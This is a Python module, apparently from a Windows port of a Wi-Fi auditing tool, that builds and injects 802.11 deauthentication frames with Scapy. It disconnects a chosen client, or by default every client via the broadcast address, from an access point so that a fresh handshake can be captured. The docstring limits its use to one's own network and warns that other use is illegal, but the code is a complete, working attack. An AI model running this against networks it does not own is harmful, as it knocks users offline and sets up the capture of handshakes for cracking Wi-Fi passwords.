"""
Deauthentication — for auditing YOUR OWN access point only.

Sends 802.11 deauth frames (reason 7) from the monitor-mode adapter
to disconnect a client from your AP (or broadcast, all clients),
exactly the mechanism the original Linux tool uses to force a fresh
handshake for capture. Requires monitor mode + an injection-capable
adapter; on most built-in Windows laptop cards the driver refuses
injection and this fails cleanly with that explanation.

Legal note (same as the original project): running this against a
network you do not own is illegal in almost all countries.
"""

from .capture import capabilities


def send_deauth(ap_mac, client_mac="FF:FF:FF:FF:FF:FF", count=10,
                iface_hint=None, log=print):
    caps = capabilities()
    if not caps["monitor"]:
        raise RuntimeError(
            "deauth needs monitor mode: install Npcap with raw 802.11 "
            "support and use an adapter whose driver exposes monitor "
            "mode (most built-in laptop cards cannot).")
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp
    from scapy.config import conf

    iface = iface_hint
    if iface is None:
        import re
        for i in conf.ifaces.values():
            name = (getattr(i, "name", "") or "") + \
                   (getattr(i, "description", "") or "")
            if re.search(r"wi-?fi|wireless|802\.11|wlan", name, re.I):
                iface = i
                break
    frame = (RadioTap() /
             Dot11(addr1=client_mac, addr2=ap_mac, addr3=ap_mac) /
             Dot11Deauth(reason=7))
    log(f"[*] Sending {count} deauth frames: {ap_mac} -> {client_mac}")
    try:
        sendp(frame, iface=iface, count=count, inter=0.1, verbose=False)
    except Exception as e:
        raise RuntimeError(
            f"injection failed ({e}). The adapter/driver likely does "
            "not support packet injection on Windows.") from e
    log("[*] Deauth burst done")
